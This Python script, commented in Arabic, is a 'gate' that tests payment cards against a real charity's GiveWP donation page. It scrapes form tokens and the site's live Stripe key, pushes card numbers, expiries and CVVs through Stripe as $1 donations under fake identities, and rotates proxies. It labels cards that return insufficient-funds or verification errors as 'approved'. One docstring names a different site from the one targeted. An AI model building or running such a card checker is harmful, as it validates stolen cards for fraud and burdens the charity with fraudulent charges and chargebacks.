import requests, re, random, sys, os, time, base64
from html import unescape
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# استيراد دوال البروكسي من luma_gateway لتوحيد النظام
from gates.luma import format_proxy_for_requests, create_session_with_proxy, release_proxy, get_available_proxy, DIRECT_CONNECTION_LABEL, get_proxy_display_name

SITE_URL = 'https://ciscranbourne.org.au/donate/'
BASE_URL = 'https://ciscranbourne.org.au'
CLEAN_URL = 'https://ciscranbourne.org.au/donate/'
IFRAME_URL = SITE_URL
UA = 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36'
DOMAIN = 'ciscranbourne.org.au'
BROWSER_COOKIES = {}

def extract_data(proxy_str=None):
    """جلب بيانات النموذج مع دعم البروكسي ونظام Failover"""
    try:
        session = create_session_with_proxy(proxy_str)
        if BROWSER_COOKIES:
            for ck, cv in BROWSER_COOKIES.items():
                session.cookies.set(ck, cv, domain=DOMAIN)
        
        headers = {'User-Agent': UA, 'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'}
        
        try:
            r = session.get(IFRAME_URL, headers=headers, timeout=30)
            html = r.text
        except Exception as e:
            # إذا فشل البروكسي، نحاول بالـ Direct IP فوراً
            if proxy_str:
                session = create_session_with_proxy(None)
                r = session.get(IFRAME_URL, headers=headers, timeout=30)
                html = r.text
            else:
                raise e

        if 'givewp-route=donation-form-view' in html and 'givewp-route-signature' not in html:
            fid = re.search(r'form-id[=]+(\d+)', html)
            if fid:
                iframe = f'{BASE_URL}/?givewp-route=donation-form-view&form-id={fid.group(1)}'
                r2 = session.get(iframe, headers=headers, timeout=30)
                html = r2.text
        
        fp = re.search(r'name="give-form-id-prefix" value="(.*?)"', html)
        fi = re.search(r'name="give-form-id" value="(.*?)"', html)
        nc = re.search(r'name="give-form-hash" value="(.*?)"', html)
        pk = re.search(r'(pk_live_[A-Za-z0-9_-]+)', html)
        
        if not all([fp, fi, nc, pk]):
            return None
            
        sa = re.search(r'(acct_[A-Za-z0-9]+)', html)
        return {
            'fp': fp.group(1), 'fi': fi.group(1), 'nc': nc.group(1),
            'pk': pk.group(1), 'sa': sa.group(1) if sa else '',
            'session': session,
            'is_direct': not bool(session.proxies)
        }
    except:
        return None

def extract_stripe_response(text, proxy_display='Direct'):
    error_div = re.search(r'class="give_notices give_errors">(.*?)</div>\s*</div>', text, re.DOTALL)
    if error_div:
        raw_error = error_div.group(1)
        clean_error = re.sub(r'<[^>]+>', '', raw_error)
        clean_error = unescape(clean_error).strip()
        clean_error = re.sub(r'\s+', ' ', clean_error)
        clean_error = clean_error.replace('Error:', '').strip()
        
        status = "Stripe Response"
        if 'Your card was declined' in clean_error: status = "declined"
        elif 'insufficient funds' in clean_error.lower(): status = "approved"
        elif 'security' in clean_error.lower(): status = "approved"
        elif 'card number is incorrect' in clean_error.lower(): status = "declined"
        elif 'expiration' in clean_error.lower(): status = "declined"
        elif 'processing error' in clean_error.lower(): status = "declined"
        elif 'lost' in clean_error.lower() or 'stolen' in clean_error.lower(): status = "declined"
        elif 'fraud' in clean_error.lower(): status = "declined"
        elif 'do not honor' in clean_error.lower(): status = "declined"
        elif 'minimum donation' in clean_error.lower(): status = "Gateway Error"
        elif 'robot' in clean_error.lower() or 'captcha' in clean_error.lower(): status = "Gateway Error"
        elif any(key in clean_error.lower() for key in ['OTP', '3d', 'verification', 'authenticate']): status = "approved"

        return {
            'status': status,
            'message': clean_error if status != "approved" else "OTP_REQUIRED 🔑",
            'card_info': {},
            'proxy_ip': proxy_display
        }

    if 'give-donation-confirmation' in text or 'donation-confirmation' in text:
        return {'status': 'Charged', 'message': 'Donation confirmed', 'card_info': {}, 'proxy_ip': proxy_display}
    if 'Thank you for your donation' in text:
        return {'status': 'Charged', 'message': 'Thank you for your donation', 'card_info': {}, 'proxy_ip': proxy_display}
    if 'receipt' in text.lower() and 'donation' in text.lower() and 'give_error' not in text:
        return {'status': 'Charged', 'message': 'Payment succeeded', 'card_info': {}, 'proxy_ip': proxy_display}
    
    notice_div = re.search(r'class="give_notices[^"]*">(.*?)</div>', text, re.DOTALL)
    if notice_div:
        cn = re.sub(r'<[^>]+>', '', notice_div.group(1))
        cn = unescape(cn).strip()
        cn = re.sub(r'\s+', ' ', cn)
        return {'status': 'Stripe Response', 'message': cn, 'card_info': {}, 'proxy_ip': proxy_display}
    
    return {'status': 'Unknown', 'message': 'Unknown Response', 'card_info': {}, 'proxy_ip': proxy_display}
def montanadon(ccx, proxy_str=None):
    """بوابة Stripe الجديدة لموقع better-future.org مع دعم البروكسي ونظام Failover"""
    if not proxy_str:
        proxy_str = get_available_proxy()
    
    proxy_display = get_proxy_display_name(proxy_str) if proxy_str else DIRECT_CONNECTION_LABEL
    
    try:
        ccx = ccx.strip()
        parts = ccx.split('|')
        if len(parts) < 4:
            return {'status': 'error', 'message': 'INVALID_FORMAT', 'card_info': {}, 'proxy_ip': proxy_display}
        
        cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]
        yy_short = yy if len(yy) == 2 else yy[-2:]
        email = f'mejor{random.randint(100,999)}@gmail.com'
        
        d = extract_data(proxy_str)
        if not d:
            if proxy_str: release_proxy(proxy_str)
            return {'status': 'error', 'message': 'EXTRACT_FAILED', 'card_info': {}, 'proxy_ip': proxy_display}
        
        # تحديث معلومات البروكسي إذا تم التحويل للـ Direct
        if d.get('is_direct'):
            if proxy_str: release_proxy(proxy_str)
            proxy_str = None
            proxy_display = DIRECT_CONNECTION_LABEL

        s = d['session']
        fp, fi, nc, pk, sa = d['fp'], d['fi'], d['nc'], d['pk'], d['sa']
        sa_param = f'&_stripe_account={sa}' if sa else ''
        
        headers_ajax = {
            'origin': BASE_URL, 'referer': SITE_URL,
            'user-agent': UA, 'x-requested-with': 'XMLHttpRequest',
        }
        data_ajax = {
            'give-honeypot': '', 'give-form-id-prefix': fp, 'give-form-id': fi,
            'give-form-title': 'Give a Donation', 'give-current-url': SITE_URL,
            'give-form-url': SITE_URL, 'give-form-minimum': '1.00',
            'give-form-maximum': '999999.99', 'give-form-hash': nc,
            'give-price-id': 'custom', 'give-amount': '1.00',
            'give_stripe_payment_method': '', 'payment-mode': 'stripe',
            'give_first': 'mejor', 'give_last': 'mejor', 'give_email': email,
            'give_comment': '', 'card_name': 'mejor', 'billing_country': 'US',
            'card_address': 'mejor sj', 'card_address_2': '', 'card_city': 'tomrr',
            'card_state': 'NY', 'card_zip': '10090', 'give_action': 'purchase',
            'give-gateway': 'stripe', 'action': 'give_process_donation', 'give_ajax': 'true',
        }
        
        try:
            s.post(f'{BASE_URL}/wp-admin/admin-ajax.php', headers=headers_ajax, data=data_ajax, timeout=30)
        except:
            pass # استمرار حتى لو فشل الأياكس
        
        headers_stripe = {
            'authority': 'api.stripe.com', 'accept': 'application/json',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com', 'referer': 'https://js.stripe.com/',
            'user-agent': UA,
        }
        stripe_data = f'type=card&billing_details[name]=mejor++mejor+&billing_details[email]={email}&billing_details[address][line1]=mejor+sj&billing_details[address][line2]=&billing_details[address][city]=tomrr&billing_details[address][state]=NY&billing_details[address][postal_code]=10090&billing_details[address][country]=US&card[number]={cc}&card[cvc]={cvv}&card[exp_month]={mm}&card[exp_year]={yy_short}&guid=d4c7a0fe-24a0-4c2f-9654-3081cfee930d&muid=3b562720-d431-4fa4-b092-278d4639a6f3&sid=70a0ddd2-988f-425f-9996-372422a311c4&payment_user_agent=stripe.js%2F78c7eece1c%3B+stripe-js-v3%2F78c7eece1c%3B+split-card-element&referrer={CLEAN_URL}&time_on_page=85758&key={pk}{sa_param}'
        
        try:
            e = s.post('https://api.stripe.com/v1/payment_methods', headers=headers_stripe, data=stripe_data, timeout=30)
            sr = e.json()
        except Exception as e_stripe:
            # إذا فشل الاتصال بسترايب عبر البروكسي، نحاول بالـ Direct IP
            if not d.get('is_direct'):
                s = create_session_with_proxy(None)
                proxy_display = DIRECT_CONNECTION_LABEL
                e = s.post('https://api.stripe.com/v1/payment_methods', headers=headers_stripe, data=stripe_data, timeout=30)
                sr = e.json()
            else:
                raise e_stripe
        
        if 'error' in sr:
            em = sr['error'].get('message', 'Unknown')
            ec = sr['error'].get('code', 'unknown')
            ed = sr['error'].get('decline_code', '')
            if proxy_str: release_proxy(proxy_str)
            return {
                'status': 'error',
                'message': f"{ec} |  {ed} | {em}",
                'card_info': {},
                'proxy_ip': proxy_display
            }
            
        pm_id = sr['id']
        headers_final = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': BASE_URL, 'referer': SITE_URL,
            'upgrade-insecure-requests': '1', 'user-agent': UA,
        }
        params_final = {'payment-mode': 'stripe', 'form-id': fi}
        data_final = {
            'give-honeypot': '', 'give-form-id-prefix': fp, 'give-form-id': fi,
            'give-form-title': 'Give a Donation', 'give-current-url': SITE_URL,
            'give-form-url': SITE_URL, 'give-form-minimum': '1.00',
            'give-form-maximum': '999999.99', 'give-form-hash': nc,
            'give-price-id': 'custom', 'give-amount': '1.00',
            'give_stripe_payment_method': pm_id, 'payment-mode': 'stripe',
            'give_first': 'mejor', 'give_last': 'mejor', 'give_email': email,
            'give_comment': '', 'card_name': 'mejor', 'billing_country': 'US',
            'card_address': 'mejor sj', 'card_address_2': '', 'card_city': 'tomrr',
            'card_state': 'NY', 'card_zip': '10090', 'give_action': 'purchase',
            'give-gateway': 'stripe',
        }
        
        try:
            r4 = s.post(CLEAN_URL, params=params_final, headers=headers_final, data=data_final, timeout=30)
        except Exception as e_final:
            if not d.get('is_direct'):
                s = create_session_with_proxy(None)
                proxy_display = DIRECT_CONNECTION_LABEL
                r4 = s.post(CLEAN_URL, params=params_final, headers=headers_final, data=data_final, timeout=30)
            else:
                raise e_final
        
        if proxy_str: release_proxy(proxy_str)
        return extract_stripe_response(r4.text, proxy_display)
        
    except Exception as e:
        if proxy_str: release_proxy(proxy_str)
        return {'status': 'error', 'message': f'ERROR: {str(e)}', 'card_info': {}, 'proxy_ip': proxy_display}



